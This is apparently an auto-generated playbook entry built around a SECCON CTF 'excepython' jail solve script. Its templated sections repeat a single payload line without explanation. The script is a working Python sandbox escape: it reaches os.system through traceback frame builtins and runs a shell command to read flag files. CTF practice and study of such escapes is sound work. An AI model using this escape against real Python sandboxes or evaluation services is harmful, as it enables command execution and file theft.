# solution

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-70D7B32F64AB1030`
> Repository: jesusgavancho/my-ctf-challenges
> Original path: challenges/202512_SECCON_CTF_14_Quals/jail/excepython/solution/solve.py
> Source: https://github.com/jesusgavancho/my-ctf-challenges/blob/325bbde6aaf1b2b2d07f3ddedf734094af81ec94/challenges/202512_SECCON_CTF_14_Quals/jail/excepython/solution/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** My CTF Challenges
**Difficulty:** 

## Description

ex.__traceback__.tb_frame.f_builtins["__import__"]("os").system("cat /f*")

## Concept

ex.__traceback__.tb_frame.f_builtins["__import__"]("os").system("cat /f*")

## Objective

Use the documented solution script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solution
- miscellaneous

## Phases

### analysis: Review the documented script

ex.__traceback__.tb_frame.f_builtins["__import__"]("os").system("cat /f*")

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solution

Run the documented solution script with challenge-specific values.

```python
import ptrlib
import os

io = ptrlib.Socket(
    os.getenv("SECCON_HOST", "localhost"),
    int(os.getenv("SECCON_PORT", 5000)),
)
io.debug = True

io.sendlineafter(
    "jail> ",
    r"""
    "{0\x2e__class__\x2e__base__\x2e__getattribute__\x2ex}".format([])
    """.strip(),
)

# ex.__traceback__.tb_frame.f_builtins["__import__"]("os").system("cat /f*")

io.sendlineafter(
    "jail> ",
    """
    [f := ex.obj] and
    [o := ex] and
    [
        [
            [[k := "__traceback__"] and [g := f]] if i == 0 else
            [[k := "tb_frame"] and [g := f]] if i == 1 else
            [[k := "f_builtins"] and [g := f]] if i == 2 else
            [[g := o["__import__"]] and [o := "os"]] if i == 3 else
            [[k := "system"] and [g := f]] if i == 4 else
            [[k := "x"] and [g := f]]
        ] and [o := g(o, k)]
        for i in {0} | {1} | {2} | {3} | {4} | {5}
    ]
    """.strip().replace(
        "\n", " "
    ),
)

io.sendlineafter(
    "jail> ",
    """
    ex.obj("cat /flag-*")
    """.strip(),
)

print(io.recvline().decode().strip())
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `jesusgavancho/my-ctf-challenges`
- Path: `challenges/202512_SECCON_CTF_14_Quals/jail/excepython/solution/solve.py`
- Commit: `325bbde6aaf1b2b2d07f3ddedf734094af81ec94`
- URL: https://github.com/jesusgavancho/my-ctf-challenges/blob/325bbde6aaf1b2b2d07f3ddedf734094af81ec94/challenges/202512_SECCON_CTF_14_Quals/jail/excepython/solution/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
